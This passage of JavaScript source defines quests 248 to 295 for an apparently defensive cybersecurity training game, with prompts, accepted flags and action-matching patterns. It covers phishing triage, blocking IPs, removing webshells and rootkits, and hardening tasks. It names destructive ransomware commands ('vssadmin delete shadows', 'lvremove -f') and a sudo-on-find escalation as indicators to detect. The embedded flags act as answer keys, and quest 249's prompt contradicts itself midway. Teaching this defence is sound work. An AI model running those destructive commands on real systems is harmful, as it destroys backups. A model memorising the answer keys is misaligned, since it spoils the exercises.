    '[ELITE FORENSICS] Correlate 3 live workstation artifacts: auth.log brute-force IP (185.220.101.45), rogue beacon PID from "ps aux" (4821), and audit.log execve syscall (59). Run "hmac 185.220.101.45 4821:59" and submit the first 10 hex chars!',
    ['__HMAC_Q248__'],
    'Correlate auth.log + ps aux + audit.log, then run: hmac 185.220.101.45 4821:59 -> first 10 hex chars!', 'grep',
    'Correlating network logs, live process trees, and kernel auditd syscalls builds airtight forensic incident timelines.',
    { category: 'Forensics', difficultyFeel: 'Apex Boss' }),

  makeQuest(249, 'elite', 'Crypto // 5-Layer Apex Boss', 'ELITE Crypto Boss: 5-Stage Offline Cipher Gauntlet',
    `[ELITE CRYPTO] Break all 5 layers offline (URL -> Base64 -> Hex -> XOR 0x3A -> Rev): "${urlEnc(b64(hex(xorHex(rev('FS{FIVE_LAYER_APEX}'), 0x3a).replace(/\s+/g, ''))))}". Wait — use clean 4-stage URL -> Base64 -> Repeating-XOR("GUARD") -> Rev: "${urlEnc(b64(xorKeyHex(rev('FS{FIVE_LAYER_APEX}'), 'GUARD')))}"! Chain: urldec -> b64dec -> xor GUARD -> rev!`,
    ['fs{five_layer_apex}'],
    'Chain: urldec <blob> -> b64dec <out> -> xor GUARD <out> -> rev <out>', 'autodecode',
    'Deobfuscating 4+ stacked encoding & cipher layers offline proves elite cryptanalysis precision.',
    { category: 'Crypto', difficultyFeel: 'Apex Boss' }),

  makeQuest(250, 'elite', 'Grandmaster Finale // All 9 Categories', 'GRANDMASTER CAPSTONE (250/250): Unbreakable White-Hat Seal',
    `[🏆 FINAL BOSS 250/250] Synthesize your mastery across ALL 9 CTF Categories (Web, Crypto, Forensics, OSINT, Reversing, Pwn Defense, Stego, Misc, Mobile & Hardware)! Unwrap this final 4-layer Sovereign Seal: "${b64(xorKeyHex(rev(atbash('FS{CISO_GRANDMASTER_250}')), 'APEX'))}" (b64dec -> xor APEX -> rev -> atbash) to unlock FULL UNRESTRICTED WORLD CYBER-INTEL & TIER-1 WALL OF FAME!`,
    ['fs{ciso_grandmaster_250}', 'ciso_grandmaster_250'],
    'Chain: b64dec <seal> -> xor APEX <out> -> rev <out> -> atbash <out> -> flag FS{CISO_GRANDMASTER_250}', 'b64dec',
    'CONGRATULATIONS! You mastered all 250 core missions — now advance into Missions 251–300 (Citizen Anti-Scam, National Infrastructure & Sovereign Cyber Defense)!',
    { category: 'Crypto', difficultyFeel: 'Apex Boss' }),

  /* ==================== +50 ETHICAL REAL-WORLD CITIZEN, ENTERPRISE & NATIONAL CYBER-DEFENSE MISSIONS (251 - 300) ==================== */
  /* --- 10 NEW EASY MISSIONS (251 - 260): Anti-Scam, Anti-Phishing & Citizen Protection --- */
  makeQuest(251, 'easy', 'Anti-Scam & Email DFIR', 'Citizen Shield #01: Spoofed Gov Tax Phishing Punycode Audit',
    '[ANTI-SCAM LAB] A scam ring emailed citizens claiming a fake tax refund! Run "mail-inspect phishing_gov.eml", spot the Punycode lookalike Return-Path (xn--...), and Base64-decode the ?tok= payload via "b64dec"!',
    ['fs{phish_punycode_251}'],
    'Chain: mail-inspect phishing_gov.eml -> b64dec <tok_value>', 'mail-inspect',
    'Inspecting Return-Path, Authentication-Results (SPF/DKIM/DMARC), and xn-- Punycode domains protects citizens from fake government portals.',
    { category: 'Forensics' }),

  makeQuest(252, 'easy', 'Anti-Scam & Email DFIR', 'Citizen Shield #02: Fake Bank OTP Scam Tracker Extraction',
    '[ANTI-SCAM LAB] Run "mail-inspect scam_bank.eml" to expose a Reply-To hijack attempting to steal citizens\' 6-digit SMS OTPs — decode Embedded-Tracker-Hex via "hex2txt"!',
    ['fs{scam_otp_phish_252}'],
    'Chain: mail-inspect scam_bank.eml -> hex2txt <hex>', 'mail-inspect',
    'Real banks never demand 6-digit OTP codes via urgent email links; stripping tracker IOCs helps CERT shut down scam relays fast.',
    { category: 'Forensics' }),

  makeQuest(253, 'easy', 'Anti-Scam & Email DFIR', 'Citizen Shield #03: CEO Typosquatting BEC Header Hunt',
    '[ANTI-SCAM LAB] Inspect "mail-inspect bec_wire.eml" — scammers swapped "ll" for "11" in the sender domain to trick finance staff! Extract the Audit-IOC FS{...} flag!',
    ['fs{bec_typosquat_253}'],
    'Run: mail-inspect bec_wire.eml and read the Audit-IOC line.', 'mail-inspect',
    'Typosquatted domains ("payro11") plus urgency pressure ("DO NOT CALL") are textbook Business Email Compromise indicators.',
    { category: 'Forensics' }),

  makeQuest(254, 'easy', 'Anti-Scam Defense', 'Citizen Shield #04: Live Phishing Relay IP Firewall Block',
    '[⚡ LIVE ACTION] From "mail-inspect phishing_gov.eml", identify the scam relay IP (203.0.113.211) that failed SPF and BLOCK it LIVE on the perimeter gateway via "ufw deny from 203.0.113.211"!',
    ['fs{blocked_phish_211}'],
    'Step 1: mail-inspect phishing_gov.eml  |  Step 2: ufw deny from 203.0.113.211', 'ufw',
    'Blocking verified phishing relay IPs immediately halts bulk scam waves targeting employees and citizens.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+)203\\.0\\.113\\.211\\b'], actionExample: 'ufw deny from 203.0.113.211' }),

  makeQuest(255, 'easy', 'Anti-Scam Defense', 'Citizen Shield #05: Live Scam Domain DNS Sinkhole',
    '[⚡ LIVE ACTION] Protect every workstation on the local network from accidentally visiting fake banking/gov scam domains by enabling protective DNS sinkholing LIVE via "patch dns sinkhole"!',
    ['fs{patch_dns_sinkhole}'],
    'Execute live command: patch dns sinkhole', 'patch',
    'Protective DNS sinkholes redirect known scam and malware domains to a safe warning page before any credential is entered.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+dns\\s+sinkhole$'], actionExample: 'patch dns sinkhole' }),

  makeQuest(256, 'easy', 'Anti-Scam Defense', 'Citizen Shield #06: Live Lookalike & Punycode Mail Filter',
    '[⚡ LIVE ACTION] Block incoming typosquatted and xn-- Punycode homograph domains at the mail gateway LIVE via "patch mail block-lookalike"!',
    ['fs{patch_mail_lookalike}'],
    'Execute live command: patch mail block-lookalike', 'patch',
    'Quarantining newly registered lookalike and Punycode lookalike domains neutralizes impersonation scams before they reach inboxes.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+mail\\s+block-lookalike$'], actionExample: 'patch mail block-lookalike' }),

  makeQuest(257, 'easy', 'Anti-Scam & OSINT', 'Citizen Shield #07: Scam Infrastructure IOC Extraction',
    '[OSINT/DFIR LAB] Run built-in "iocs Scam alert from 198.51.100.144 via https://fake-aid.invalid contact fraud@scam.invalid CVE-2026-9901" to test offline IOC extraction — submit the extracted IPv4!',
    ['198.51.100.144'],
    'Run: iocs Scam alert from 198.51.100.144 ... and read IPv4.', 'iocs',
    'Extracting structured IOCs (IPs, URLs, emails, hashes) lets defenders file clean takedown tickets with registrars and CERTs.',
    { category: 'OSINT' }),

  makeQuest(258, 'easy', 'Anti-Scam & Crypto', 'Citizen Shield #08: Fake Support Wallet Seed Audit Education',
    `[CRYPTO LAB] Scammers lure victims into pasting 12-word recovery phrases on phishing sites! Decode this offline citizen-safety warning (Base64): "${b64('FS{NEVER_SHARE_SEED_258}')}" via "b64dec"!`,
    ['fs{never_share_seed_258}'],
    'Run: b64dec <string>', 'b64dec',
    'No legitimate developer, bank, or government agency will EVER ask for your 12/24-word seed phrase or OTP code.',
    { category: 'Crypto' }),

  makeQuest(259, 'easy', 'Anti-Scam Defense', 'Citizen Shield #09: Lawful CERT Scam Report Hash Seal',
    '[DFIR LAB] Prepare tamper-proof evidence for police/CERT takedown: hash the evidence string "cert-phish-203.0.113.211" with "hash cert-phish-203.0.113.211" and submit the first 10 hex chars!',
    ['__HASH_Q259__'],
    'Run: hash cert-phish-203.0.113.211 -> first 10 hex chars of SHA-256.', 'hash',
    'Attaching SHA-256 digests and UTC timestamps preserves legal chain-of-custody when reporting cybercrime to authorities.',
    { category: 'Forensics' }),

  makeQuest(260, 'easy', 'Anti-Scam Defense', 'Citizen Shield #10: Live Citizen Browser Phishing Guard',
    '[⚡ LIVE ACTION] Enforce strict browser Safe-Browsing & DNS-over-HTTPS anti-scam filtering across managed endpoints LIVE via "patch browser safe-guard"!',
    ['fs{patch_browser_guard}'],
    'Execute live command: patch browser safe-guard', 'patch',
    'Hardened browser policies block malicious redirects, drive-by downloads, and fake login popups for everyday users.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+browser\\s+safe-guard$'], actionExample: 'patch browser safe-guard' }),

  /* --- 12 NEW NORMAL/MEDIUM MISSIONS (261 - 272): National Infrastructure, Portal Defacement & Linux Persistence Defense --- */
  makeQuest(261, 'normal', 'Portal Defacement DFIR', 'Infra Shield #01: Live Webshell Backdoor Eradication',
    '[⚡ LIVE ACTION] A defacement actor planted a hidden webshell at "/var/www/html/.shell.php"! Inspect it via "cat /var/www/html/.shell.php" then eradicate it LIVE using "rm /var/www/html/.shell.php"!',
    ['fs{webshell_eradicated_261}'],
    'Step 1: cat /var/www/html/.shell.php  |  Step 2: rm /var/www/html/.shell.php', 'rm',
    'Finding hidden dotfile webshells (.shell.php) and closing the upload flaw stops repeated public portal defacements.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^rm\\s+(-[rf]+\\s+)?/var/www/html/\\.shell\\.php$'], actionExample: 'rm /var/www/html/.shell.php' }),

  makeQuest(262, 'normal', 'Linux Persistence DFIR', 'Infra Shield #02: Live Rogue Systemd Timer Eradication',
    '[⚡ LIVE ACTION] Run "systemctl list-timers" to spot a rogue persistence timer ("rogue-sync.timer") silently replanting malware! Disable it LIVE via "systemctl disable rogue-sync.timer"!',
    ['fs{systemd_persist_262}'],
    'Step 1: systemctl list-timers  |  Step 2: systemctl disable rogue-sync.timer', 'systemctl',
    'Auditing systemd timers alongside cron jobs is essential on modern Linux servers because attackers hide persistence in /etc/systemd/system.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^systemctl\\s+(disable|stop|mask)(\\s+--now)?\\s+rogue-sync\\.timer$'], actionExample: 'systemctl disable rogue-sync.timer' }),

  makeQuest(263, 'normal', 'Linux Rootkit Defense', 'Infra Shield #03: Live LD_PRELOAD Userland Rootkit Removal',
    '[⚡ LIVE ACTION] Inspect "/etc/ld.so.preload" via "cat /etc/ld.so.preload" — a stealth userland rootkit (.libhide.so) hooks every process! Eradicate it LIVE via "rm /etc/ld.so.preload"!',
    ['fs{ld_preload_clean_263}'],
    'Step 1: cat /etc/ld.so.preload  |  Step 2: rm /etc/ld.so.preload', 'rm',
    'Inspecting /etc/ld.so.preload catches userland rootkits that hide rogue processes and files from standard tools.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^rm\\s+(-[rf]+\\s+)?/etc/ld\\.so\\.preload$'], actionExample: 'rm /etc/ld.so.preload' }),

  makeQuest(264, 'normal', 'Linux Privilege Defense', 'Infra Shield #04: Live Sudoers NOPASSWD Escalation Lock',
    '[⚡ LIVE ACTION] Inspect "/etc/sudoers.d/ops" via "cat /etc/sudoers.d/ops" — www-data has passwordless sudo on /usr/bin/find (instant root escalation)! Seal sudoers LIVE via "patch sudoers restrict"!',
    ['fs{sudoers_nopass_264}', 'fs{patch_sudoers}'],
    'Step 1: cat /etc/sudoers.d/ops  |  Step 2: patch sudoers restrict', 'patch',
    'Never grant web service accounts (www-data) NOPASSWD sudo rights on binaries like find, vim, python, or tar.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+sudoers\\s+restrict$'], actionExample: 'patch sudoers restrict' }),

  makeQuest(265, 'normal', 'DDoS & Availability Defense', 'Infra Shield #05: Layer-7 HTTP Flood Log Triage',
    '[FORENSICS LAB] Inspect "/var/log/nginx/ddos.log" via "cat /var/log/nginx/ddos.log" — spot the 18,400 req/s flood hitting /login and capture its FS{...} tag!',
    ['fs{ddos_l7_200}'],
    'Run: cat /var/log/nginx/ddos.log', 'cat',
    'Correlating HTTP 429 spikes and source subnets rapidly separates real Layer-7 DDoS floods from normal traffic surges.',
    { category: 'Forensics' }),

  makeQuest(266, 'normal', 'DDoS & Availability Defense', 'Infra Shield #06: Live Layer-7 Flood Source Block',
    '[⚡ LIVE ACTION] Block the active Layer-7 DDoS source IP discovered in "/var/log/nginx/ddos.log" (198.51.100.200) LIVE via "ufw deny from 198.51.100.200"!',
    ['fs{blocked_ddos_200}'],
    'Step 1: cat /var/log/nginx/ddos.log  |  Step 2: ufw deny from 198.51.100.200', 'ufw',
    'Dropping abusive flood sources at the edge firewall protects origin CPU and database connection pools.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+)198\\.51\\.100\\.200\\b'], actionExample: 'ufw deny from 198.51.100.200' }),

  makeQuest(267, 'normal', 'DDoS & Availability Defense', 'Infra Shield #07: Live Kernel TCP SYN-Cookies Activation',
    '[⚡ LIVE ACTION] "/var/log/nginx/ddos.log" flagged tcp_syn_backlog at 99% with syncookies OFF! Enable kernel SYN-flood protection LIVE via "patch ddos syn-cookies"!',
    ['fs{patch_ddos_syncookies}'],
    'Execute live command: patch ddos syn-cookies', 'patch',
    'net.ipv4.tcp_syncookies=1 keeps public servers responsive during heavy TCP SYN floods without exhausting backlog queues.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+ddos\\s+syn-cookies$'], actionExample: 'patch ddos syn-cookies' }),

  makeQuest(268, 'normal', 'Web Integrity Defense', 'Infra Shield #08: Live File Integrity Monitoring (FIM) Lock',
    '[⚡ LIVE ACTION] Protect public webroot files against silent defacement by enabling real-time File Integrity Monitoring (Wazuh/AIDE) LIVE via "patch integrity fim-lock"!',
    ['fs{patch_fim_lock}'],
    'Execute live command: patch integrity fim-lock', 'patch',
    'Real-time FIM alerts defenders within seconds if any unauthorized file is dropped or altered inside /var/www/html.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+integrity\\s+fim-lock$'], actionExample: 'patch integrity fim-lock' }),

  makeQuest(269, 'normal', 'DNS & PKI Defense', 'Infra Shield #09: Sovereign Portal DNS CAA Certificate Lock',
    '[OSINT/DNS LAB] Query "dig gov-portal.fs.local" to inspect its CAA (Certification Authority Authorization) record restricting which CA can issue TLS certificates, and submit its FS{...} flag!',
    ['fs{gov_caa_lock_269}'],
    'Run: dig gov-portal.fs.local and read the CAA record.', 'dig',
    'DNS CAA records stop rogue or compromised certificate authorities from minting unauthorized TLS certs for your domain.',
    { category: 'OSINT' }),

  makeQuest(270, 'normal', 'DNS & PKI Defense', 'Infra Shield #10: Live DNS CAA Enforcement Patch',
    '[⚡ LIVE ACTION] Lock certificate issuance strictly to authorized CAs across all public domains LIVE via "patch dns caa-lock"!',
    ['fs{patch_dns_caa}'],
    'Execute live command: patch dns caa-lock', 'patch',
    'Pairing DNS CAA with Certificate Transparency monitoring catches misissued certificates immediately.',
    { category: 'OSINT', missionType: 'live-action', actionPatterns: ['^patch\\s+dns\\s+caa-lock$'], actionExample: 'patch dns caa-lock' }),

  makeQuest(271, 'normal', 'DDoS & Availability Defense', 'Infra Shield #11: Live Edge Rate-Limit & Challenge Zone',
    '[⚡ LIVE ACTION] Enable adaptive Layer-7 request rate zones on /login and API endpoints LIVE via "patch ddos rate-zone"!',
    ['fs{patch_ddos_ratezone}'],
    'Execute live command: patch ddos rate-zone', 'patch',
    'Layered rate limiting absorbs automated floods at the reverse proxy while keeping legitimate citizens online.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+ddos\\s+rate-zone$'], actionExample: 'patch ddos rate-zone' }),

  makeQuest(272, 'normal', 'Web & Crypto Defense', 'Infra Shield #12: Defacement Alert Double-Layer IOC Decode',
    `[CRYPTO LAB] Integrity sensor emitted an alert tag wrapped in Base32 -> Hex: "${b32(hex('FS{PORTAL_SAFE_272}'))}". Chain "b32dec" -> "hex2txt" offline!`,
    ['fs{portal_safe_272}'],
    'Chain: b32dec <blob> -> hex2txt <out> (or autodecode <blob>)', 'autodecode',
    'Offline alert decoding keeps emergency incident indicators confidential during active portal defense.',
    { category: 'Crypto' }),

  /* --- 14 NEW HARD MISSIONS (273 - 286): Enterprise SOC, Ransomware Pre-Impact, SBOM CVEs, CloudTrail & Canary Tokens --- */
  makeQuest(273, 'hard', 'Ransomware DFIR', 'SOC Defense #01: Pre-Ransomware Snapshot Wiper Detection',
    '[FORENSICS LAB] Inspect "/var/log/ransomware_edr.log" via "cat /var/log/ransomware_edr.log" — spot the T1490 recovery-inhibition attack ("lvremove -f") and capture its Ransom_Tag!',
    ['fs{ransom_t1490_stop}'],
    'Run: cat /var/log/ransomware_edr.log', 'cat',
    'Alerting on MITRE T1490 (vssadmin delete shadows / lvremove / wbadmin) catches ransomware seconds BEFORE mass encryption!',
    { category: 'Forensics' }),

  makeQuest(274, 'hard', 'Ransomware Containment', 'SOC Defense #02: Live Infected POS Host Isolation',
    '[⚡ LIVE ACTION] Stop the active ransomware burst reported in "/var/log/ransomware_edr.log" from spreading across the store LAN by isolating the host LIVE via "isolate pos-store-01"!',
    ['fs{isolated_pos_store_01}'],
    'Execute live command: isolate pos-store-01', 'isolate',
    'Immediate network isolation stops SMB/SSH lateral spread while keeping volatile memory intact for investigators.',
    { category: 'Forensics', missionType: 'live-action', actionPatterns: ['^isolate\\s+pos-store-01$'], actionExample: 'isolate pos-store-01' }),

  makeQuest(275, 'hard', 'Ransomware Recovery', 'SOC Defense #03: Live Offline Immutable Backup Verification',
    '[⚡ LIVE ACTION] Verify cryptographic SHA-256 restore integrity on your air-gapped offline backup snapshots LIVE via "patch backup verify-offline"!',
    ['fs{patch_backup_verify}'],
    'Execute live command: patch backup verify-offline', 'patch',
    'Untested backups fail during emergencies — periodic offline restore drills defeat ransomware extortion 100%.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+backup\\s+verify-offline$'], actionExample: 'patch backup verify-offline' }),

  makeQuest(276, 'hard', 'Supply Chain SBOM', 'SOC Defense #04: CycloneDX SBOM Critical CVE Hunt',
    '[FORENSICS LAB] Inspect "/opt/app/sbom.json" via "cat /opt/app/sbom.json" — locate the critical CVSS 9.1 vulnerable dependency (CVE-2026-44102) and submit its FS{...} flag!',
    ['fs{sbom_cve_44102}', 'cve-2026-44102'],
    'Run: cat /opt/app/sbom.json', 'cat',
    'Maintaining up-to-date CycloneDX SBOMs lets defenders pinpoint exposed dependencies in minutes during zero-day disclosures.',
    { category: 'Forensics' }),

  makeQuest(277, 'hard', 'Supply Chain Patching', 'SOC Defense #05: Live Vulnerable Dependency Upgrade',
    '[⚡ LIVE ACTION] Upgrade "xml-parse-lite" from vulnerable 1.2.0 to patched 1.4.2 and re-lock integrity hashes LIVE via "patch deps upgrade-safe"!',
    ['fs{patch_deps_safe}'],
    'Execute live command: patch deps upgrade-safe', 'patch',
    'Automated dependency pinning + vulnerability scanning closes supply-chain CVEs rapidly.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+deps\\s+upgrade-safe$'], actionExample: 'patch deps upgrade-safe' }),

  makeQuest(278, 'hard', 'Cloud IAM Forensics', 'SOC Defense #06: CloudTrail IAM Privilege Escalation Hunt',
    '[FORENSICS LAB] Inspect "/opt/cloud/cloudtrail.json" via "cat /opt/cloud/cloudtrail.json" — catch dev-ci-bot attaching AdministratorAccess from 203.0.113.177 and submit its auditFlag!',
    ['fs{cloudtrail_iam_177}'],
    'Run: cat /opt/cloud/cloudtrail.json', 'cat',
    'Alerting on iam:AttachUserPolicy, CreateAccessKey, and AssumeRole anomalies catches cloud account takeovers immediately.',
    { category: 'Forensics' }),

  makeQuest(279, 'hard', 'Cloud IAM Containment', 'SOC Defense #07: Live Compromised CI IAM Session Revocation',
    '[⚡ LIVE ACTION] Revoke the compromised dev-ci-bot IAM credentials and strip unauthorized AdministratorAccess LIVE via "patch iam revoke-session"!',
    ['fs{patch_iam_revoke}'],
    'Execute live command: patch iam revoke-session', 'patch',
    'Applying an explicit DenyAll policy + revoking temporary STS sessions cuts compromised cloud tokens immediately.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+iam\\s+revoke-session$'], actionExample: 'patch iam revoke-session' }),

  makeQuest(280, 'hard', 'Active Defense // Canary', 'SOC Defense #08: Honeypot Canary Tripwire Investigation',
    '[FORENSICS LAB] Inspect "/var/log/canary.log" via "cat /var/log/canary.log" — a zero-false-positive decoy file caught internal reconnaissance by svc_temp! Submit its FS{...} flag!',
    ['fs{canary_tripwire_91}'],
    'Run: cat /var/log/canary.log', 'cat',
    'Canary tokens and decoy files produce zero-false-positive alerts the instant an intruder browses sensitive directories.',
    { category: 'Forensics' }),

  makeQuest(281, 'hard', 'Active Defense // Canary', 'SOC Defense #09: Live Canary Tripwire Deployment',
    '[⚡ LIVE ACTION] Deploy decoy credential & document canary tripwires across internal file shares LIVE via "patch canary deploy"!',
    ['fs{patch_canary_deploy}'],
    'Execute live command: patch canary deploy', 'patch',
    'Ethical deception (canary tokens on your own infrastructure) catches unauthorized lateral movement early without ever hacking back.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+canary\\s+deploy$'], actionExample: 'patch canary deploy' }),

  makeQuest(282, 'hard', 'Zero-Trust PKI', 'SOC Defense #10: Live Mutual-TLS Internal CA Rotation',
    '[⚡ LIVE ACTION] Rotate internal service-mesh mTLS certificates with short 24-hour lifetimes LIVE via "patch mtls rotate-ca"!',
    ['fs{patch_mtls_rotate}'],
    'Execute live command: patch mtls rotate-ca', 'patch',
    'Short-lived mTLS certificates limit blast radius if a single microservice node is ever compromised.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+mtls\\s+rotate-ca$'], actionExample: 'patch mtls rotate-ca' }),

  makeQuest(283, 'hard', 'Supply Chain Containers', 'SOC Defense #11: Live Cosign Container Image Signature Enforcement',
    '[⚡ LIVE ACTION] Enforce cryptographic image signature verification (Sigstore Cosign) so unsigned containers cannot deploy LIVE via "patch container cosign"!',
    ['fs{patch_container_cosign}'],
    'Execute live command: patch container cosign', 'patch',
    'Verifying container image signatures in admission controllers blocks poisoned registry images completely.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+container\\s+cosign$'], actionExample: 'patch container cosign' }),

  makeQuest(284, 'hard', 'Cloud IAM Defense', 'SOC Defense #12: Live CloudTrail Escalation IP Block',
    '[⚡ LIVE ACTION] Block the unauthorized IAM escalation source IP from "/opt/cloud/cloudtrail.json" (203.0.113.177) LIVE via "ufw deny from 203.0.113.177"!',
    ['fs{blocked_cloud_177}'],
    'Step 1: cat /opt/cloud/cloudtrail.json  |  Step 2: ufw deny from 203.0.113.177', 'ufw',
    'Pairing IAM credential revocation with immediate IP containment stops rapid API replay loops.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+)203\\.0\\.113\\.177\\b'], actionExample: 'ufw deny from 203.0.113.177' }),

  makeQuest(285, 'hard', 'SOC & Crypto', 'SOC Defense #13: Ransomware Note Double-Cipher IOC Recovery',
    `[CRYPTO LAB] Analyst captured an obfuscated campaign marker in ransomware telemetry (Vigenere key "DEFEND" over plaintext): "${vigenereEnc('PROTECTTHEPEOPLE', 'DEFEND')}". Decrypt offline via "vigenere-dec DEFEND <text>"!`,
    ['protectthepeople', 'fs{protectthepeople}'],
    'Run: vigenere-dec DEFEND <ciphertext>', 'vigenere-dec',
    'Offline cryptanalysis extracts campaign identifiers cleanly to share with national CERTs and malware trackers.',
    { category: 'Crypto' }),

  makeQuest(286, 'hard', 'Web & CVSS Triage', 'SOC Defense #14: Critical Cloud IAM Takeover CVSS Scoring',
    '[BOUNTY LOGIC] Score an unauthenticated Cloud CI token leak granting full admin account takeover ("cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H") and submit the exact Base Score!',
    ['10.0', '10', '10.0 critical'],
    'Run: cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H', 'cvss',
    'Critical 10.0 infrastructure findings require immediate P0 emergency response and executive mobilization.',
    { category: 'Web' }),

  /* --- 14 NEW ELITE MISSIONS (287 - 300): Sovereign Cyber Defense, Lawful Attribution & 300/300 White-Hat Capstone --- */
  makeQuest(287, 'elite', 'Sovereign DNS Defense', 'Sovereign Shield #01: DNSSEC Zone Verification Hunt',
    '[OSINT/DNS LAB] Query "dig gov-portal.fs.local" to verify its DNSSEC DS record protecting citizens from DNS cache poisoning, and submit its FS{...} flag!',
    ['fs{gov_dnssec_44102}'],
    'Run: dig gov-portal.fs.local and read the DS record.', 'dig',
    'DNSSEC cryptographically signs DNS answers so attackers cannot silently redirect public portal traffic to spoofed IPs.',
    { category: 'OSINT' }),

  makeQuest(288, 'elite', 'Sovereign DNS Defense', 'Sovereign Shield #02: Live DNSSEC Sovereign Zone Signing',
    '[⚡ LIVE ACTION] Sign public government & enterprise DNS zones cryptographically against cache poisoning LIVE via "patch dns dnssec-sign"!',
    ['fs{patch_dns_dnssec}'],
    'Execute live command: patch dns dnssec-sign', 'patch',
    'DNSSEC + CAA + HSTS Preload form the gold-standard trust triad for national and financial domains.',
    { category: 'OSINT', missionType: 'live-action', actionPatterns: ['^patch\\s+dns\\s+dnssec-sign$'], actionExample: 'patch dns dnssec-sign' }),

  makeQuest(289, 'elite', 'Kernel Runtime Defense', 'Sovereign Shield #03: Live eBPF Runtime Syscall Containment',
    '[⚡ LIVE ACTION] Enforce kernel-level eBPF runtime security policies (blocking unexpected container execve & privilege escalation) LIVE via "patch ebpf enforce-policy"!',
    ['fs{patch_ebpf_enforce}'],
    'Execute live command: patch ebpf enforce-policy', 'patch',
    'eBPF runtime monitors (Falco/Tetragon/Cilium) block kernel-level intrusion behaviors with near-zero CPU overhead.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+ebpf\\s+enforce-policy$'], actionExample: 'patch ebpf enforce-policy' }),

  makeQuest(290, 'elite', 'Post-Quantum VPN', 'Sovereign Shield #04: Live Post-Quantum Hybrid VPN Upgrade',
    '[⚡ LIVE ACTION] Harden national & remote analyst WireGuard tunnels with hybrid pre-shared Post-Quantum keys LIVE via "patch vpn pqc-hybrid"!',
    ['fs{patch_vpn_pqc}'],
    'Execute live command: patch vpn pqc-hybrid', 'patch',
    'Hybrid post-quantum VPN key exchange protects sensitive government and forensic traffic from future quantum decryption.',
    { category: 'Crypto', missionType: 'live-action', actionPatterns: ['^patch\\s+vpn\\s+pqc-hybrid$'], actionExample: 'patch vpn pqc-hybrid' }),

  makeQuest(291, 'elite', 'Web Trust Triad', 'Sovereign Shield #05: Live HSTS Preload List Enrollment',
    '[⚡ LIVE ACTION] Enforce browser-baked HTTPS-only connections (zero first-visit HTTP downgrade window) LIVE via "patch nginx hsts-preload"!',
    ['fs{patch_hsts_preload}'],
    'Execute live command: patch nginx hsts-preload', 'patch',
    'HSTS Preload guarantees browsers never make even a single unencrypted HTTP request to critical portals.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nginx\\s+hsts-preload$'], actionExample: 'patch nginx hsts-preload' }),

  makeQuest(292, 'elite', 'Zero-Trust Identity', 'Sovereign Shield #06: Live Hardware Passkey Admin Lock',
    '[⚡ LIVE ACTION] Require phishing-resistant hardware FIDO2 keys for every admin console and production SSH bastion LIVE via "patch auth hardware-only"!',
    ['fs{patch_auth_hwonly}'],
    'Execute live command: patch auth hardware-only', 'patch',
    'Hardware-only admin authentication eliminates credential-stuffing and AiTM phishing takeovers at the root.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+auth\\s+hardware-only$'], actionExample: 'patch auth hardware-only' }),

  makeQuest(293, 'elite', 'Lawful DFIR Attribution', 'Sovereign Shield #07: Anti-Scam Multi-Email Correlation Digest',
    '[ELITE DFIR] Correlate the 2 scammer IPs from "mail-inspect phishing_gov.eml" (203.0.113.211) and "mail-inspect scam_bank.eml" (198.51.100.144): run "hash 203.0.113.211:198.51.100.144" and submit the first 10 hex chars!',
    ['__HASH_Q293__'],
    'Inspect both .eml files, then run: hash 203.0.113.211:198.51.100.144 -> first 10 hex chars!', 'mail-inspect',
    'Linking infrastructure across multiple phishing campaigns enables law enforcement to dismantle entire scam operations.',
    { category: 'Forensics', difficultyFeel: 'Apex Boss' }),

  makeQuest(294, 'elite', 'Lawful DFIR Attribution', 'Sovereign Shield #08: Multi-Layer Persistence Correlation',
    '[ELITE DFIR] Correlate all 3 persistence artifacts discovered on workstation-01 (cron 4444, systemd rogue-sync.timer, /etc/ld.so.preload): run "hmac persist-audit 4444:rogue-sync:ldpreload" and submit the first 10 hex chars!',
    ['__HMAC_Q294__'],
    'Run: hmac persist-audit 4444:rogue-sync:ldpreload -> first 10 hex chars!', 'hmac',
    'Thorough incident eradication always audits cron, systemd timers, SSH keys, sudoers, webshells, AND ld.so.preload together.',
    { category: 'Forensics', difficultyFeel: 'Apex Boss' }),

  makeQuest(295, 'elite', 'Enterprise Cloud Defense', 'Sovereign Shield #09: SBOM + CloudTrail Incident Seal',
    '[ELITE SOC] Combine the vulnerable SBOM CVE ("cat /opt/app/sbom.json" -> CVE-2026-44102) and CloudTrail escalation IP ("cat /opt/cloud/cloudtrail.json" -> 203.0.113.177): run "hash CVE-2026-44102:203.0.113.177" and submit the first 10 hex chars!',
    ['__HASH_Q295__'],
    'Check sbom.json & cloudtrail.json, then run: hash CVE-2026-44102:203.0.113.177 -> first 10 hex chars!', 'hash',
    'Correlating application CVEs with cloud IAM audit logs connects initial entry to post-exploitation privilege escalation.',
    { category: 'Forensics', difficultyFeel: 'Apex Boss' }),

